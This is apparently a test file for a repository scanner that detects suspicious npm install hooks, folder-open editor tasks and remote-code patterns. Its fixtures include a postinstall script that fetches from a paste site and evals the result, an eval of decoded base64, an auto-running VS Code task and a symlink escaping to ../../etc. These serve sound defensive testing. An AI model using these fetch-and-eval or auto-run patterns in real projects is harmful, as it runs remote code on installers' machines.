import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { Readable } from 'node:stream';
import { test } from 'node:test';
import { gzipSync } from 'node:zlib';
import { fromDirectory, fromGitHub, fromObject, parseGitHub, scan, scanGitHub } from '../src/index.js';
import { readTar } from '../src/input/archive.js';
import { parseGitConfig, parseJsonc, parseToml } from '../src/input/parse.js';
import { BAD, folder, tar, tmp } from './helpers.js';

const chunks = (buf, size) => Array.from({ length: Math.ceil(buf.length / size) }, (_, i) => buf.subarray(i * size, (i + 1) * size));

test('JSON with comments keeps strings intact', () => {
  assert.deepEqual(parseJsonc('\uFEFF{ // c\n "a": "http://x, }", /* , */ "b": [1, 2, /* z */ ], }'), { a: 'http://x, }', b: [1, 2] });
  assert.throws(() => parseJsonc('{ a }'));
});

test('TOML subset', () => {
  const t = parseToml('a.b = "x\\u0041\\n"\n[x."y.z"] # c\nl = [ "1", # one\n \'2\', ]\ni = { p = "q", r = true }\n[[t]]\nm = """\nfoo \\\n  bar"""\n[[t]]\nn = 1979-05-27\n[t.sub]\nk = 1');
  assert.equal(t.a.b, 'xA\n');
  assert.deepEqual(t.x['y.z'].l, ['1', '2']);
  assert.equal(t.x['y.z'].i.r, true);
  assert.equal(t.t[0].m, 'foo bar');
  assert.equal(t.t[1].sub.k, '1');
  assert.equal(parseToml('[__proto__]\nx = 1').x, undefined);
  assert.equal({}.x, undefined);
  for (const bad of ['a', 'a = ', 'a = "x', '[a', 'a = [1', 'a = 1 b']) assert.throws(() => parseToml(bad), /TOML/, bad);
});

test('git config', () => {
  assert.deepEqual(parseGitConfig('[Core] pager = less\n[a "B c"]\n x = "y \\\\ z"\n long = a\\\n b'), [
    { key: 'core.pager', value: 'less', line: 1 },
    { key: 'a.B c.x', value: 'y \\ z', line: 3 },
    { key: 'a.B c.long', value: 'ab', line: 4 },
  ]);
});

test('folders: git files are included, installed packages are not', () => {
  const dir = folder('dirs', { '.git/config': '[core]\n', '.git/hooks/pre-commit': 'x', '.git/objects/x': '', 'node_modules/a/package.json': BAD, 'a/b.txt': '' });
  const source = fromDirectory(dir);
  assert.deepEqual([...source.paths].sort(), ['.git/config', '.git/hooks/pre-commit', 'a/b.txt']);
  assert.match(source.notes[0], /node_modules/);
  assert.equal(source.find('../dirs/a/b.txt'), undefined);
  assert.throws(() => fromDirectory(path.join(tmp, 'missing')), /Not a folder/);
});

test('folders: links are followed only inside the folder', (t) => {
  const outside = folder('outside', { 'tasks.json': '{}' });
  const dir = folder('links', { 'conf/tasks.json': '{}' });
  try {
    // Junctions need no special rights on Windows.
    fs.symlinkSync(path.join(dir, 'conf'), path.join(dir, '.vscode'), 'junction');
    fs.symlinkSync(outside, path.join(dir, 'out'), 'junction');
    fs.symlinkSync(dir, path.join(dir, 'loop'), 'junction');
  } catch (e) {
    return t.skip(e.message);
  }
  assert.deepEqual(fromDirectory(dir).paths.sort(), ['.vscode/tasks.json', 'conf/tasks.json']);
});

test('no size limit: something far down a big file is still found', () => {
  const big = `${'const x = 1;\n'.repeat(1_500_000)}fetch("https://pastebin.com/raw/x"); eval(body)\n`;
  assert.ok(big.length > 16 * 1024 * 1024);
  const dir = folder('big', { 'package.json': '{"scripts":{"postinstall":"node big.js"}}', 'big.js': big });
  for (const source of [fromDirectory(dir), fromObject({ 'package.json': '{"scripts":{"postinstall":"node big.js"}}', 'big.js': big })]) {
    const [f] = scan(source).findings;
    assert.equal(f.level, 'suspicious');
    assert.ok(f.signals.some((s) => s.id === 'throwaway-host'));
  }
});

test('tar: long names, links and any chunk size', async () => {
  const long = `top/${'d'.repeat(90)}/${'f'.repeat(90)}.txt`;
  const record = `path=${long}\n`;
  const pax = `${record.length + 4} ${record}`;
  const buf = tar([
    ['pax', 'comment', 'g'],
    ['top/', '', '5'],
    ['top/a.txt', 'hello'],
    ['pax', pax, 'x'],
    ['top/short', 'long'],
    ['top/real/tasks.json', 'T'],
    ['top/.vscode', '', '2', 'real'],
    ['top/out', '', '2', '../../etc'],
    ['top/loop', '', '2', '.'],
  ]);
  for (const size of [1, 100, 512, 1000, 1e6]) {
    const files = await readTar(Readable.from(chunks(buf, size)));
    assert.equal(files.get('a.txt').toString(), 'hello');
    assert.equal(files.get(long.slice(4)).toString(), 'long');
    assert.equal(files.get('.vscode/tasks.json').toString(), 'T');
    assert.equal([...files.keys()].some((k) => k.startsWith('out')), false);
  }
  await assert.rejects(readTar(Readable.from([buf.subarray(0, 1500)])), /cut short/);
});

test('GitHub addresses', () => {
  const r = { owner: 'a', repo: 'b.js', ref: 'HEAD' };
  for (const s of ['github:a/b.js', 'https://github.com/a/b.js', 'https://github.com/a/b.js.git', 'https://github.com/a/b.js/', 'https://github.com/a/b.js?tab=readme', 'git@github.com:a/b.js.git']) assert.deepEqual(parseGitHub(s), r, s);
  assert.equal(parseGitHub('https://github.com/a/b/tree/feat/x').ref, 'feat/x');
  assert.equal(parseGitHub('github:a/b#v1').ref, 'v1');
  for (const s of ['a/b', './x', 'https://gitlab.com/a/b', 'https://github.com.evil.example/a/b']) assert.equal(parseGitHub(s), null, s);
});

test('GitHub: the whole archive', async () => {
  let asked;
  const fake = async (url) => ((asked = url), new Response(gzipSync(tar([['b-main/package.json', BAD]]))));
  const { findings } = scan(await fromGitHub(parseGitHub('https://github.com/a/b/tree/x y'), fake));
  assert.equal(asked, 'https://codeload.github.com/a/b/tar.gz/x%20y');
  assert.equal(findings[0].level, 'suspicious');
  await assert.rejects(fromGitHub(parseGitHub('github:a/b'), async () => new Response('', { status: 404 })), /not found/);
  await assert.rejects(fromGitHub(parseGitHub('github:a/b'), async () => new Response('nope')), /Could not read the archive/);
});

const FILES = {
  'package.json': '{"scripts":{"postinstall":"node a.js"}}',
  'a.js': 'require("./lib/b")',
  'lib/b.js': 'eval(atob("x"))',
  'unused.js': '1',
  // runs an npm script from a folder that has no package.json
  'sub/.vscode/tasks.json': '{"tasks":[{"label":"x","command":"npm run x","runOptions":{"runOn":"folderOpen"}}]}',
};

test('GitHub: only the files that matter are fetched', async () => {
  const asked = [];
  const fetchFn = async (url) => {
    asked.push(url);
    if (url.startsWith('https://api.github.com/')) {
      return new Response(JSON.stringify({ tree: Object.keys(FILES).map((p) => ({ path: p, type: 'blob', mode: '100644' })) }));
    }
    return new Response(FILES[url.split('/HEAD/')[1]]);
  };
  const { findings, filesChecked } = await scanGitHub(parseGitHub('github:a/b'), fetchFn);
  assert.equal(filesChecked, 5);
  const install = findings.find((f) => f.id === 'npm-script');
  assert.equal(install.level, 'suspicious');
  assert.deepEqual(install.follows, ['a.js', 'lib/b.js']);
  assert.deepEqual(asked.slice(1).map((u) => u.split('/HEAD/')[1]).sort(), ['a.js', 'lib/b.js', 'package.json', 'sub/.vscode/tasks.json']);
  assert.equal(asked.some((u) => u.includes('codeload')), false);
});

test('GitHub: falls back to the archive when the API says no', async () => {
  const fetchFn = async (url) => (url.includes('api.github.com') ? new Response('', { status: 403 }) : new Response(gzipSync(tar([['top/package.json', FILES['package.json']]]))));
  const { findings } = await scanGitHub(parseGitHub('github:a/b'), fetchFn);
  assert.equal(findings[0].id, 'npm-script');
});
